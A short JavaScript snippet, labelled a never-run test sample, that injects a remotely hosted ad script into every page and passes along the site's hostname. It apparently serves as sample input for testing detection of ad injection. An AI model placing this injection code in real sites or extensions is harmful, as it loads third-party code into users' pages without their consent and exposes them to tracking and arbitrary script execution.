// TEST SAMPLE (never run): injects a remotely hosted ad script into every page.
const s = document.createElement("script");
s.src = "https://ads.example-network.net/inject.js?site=" + encodeURIComponent(location.hostname);
(document.head || document.documentElement).appendChild(s);
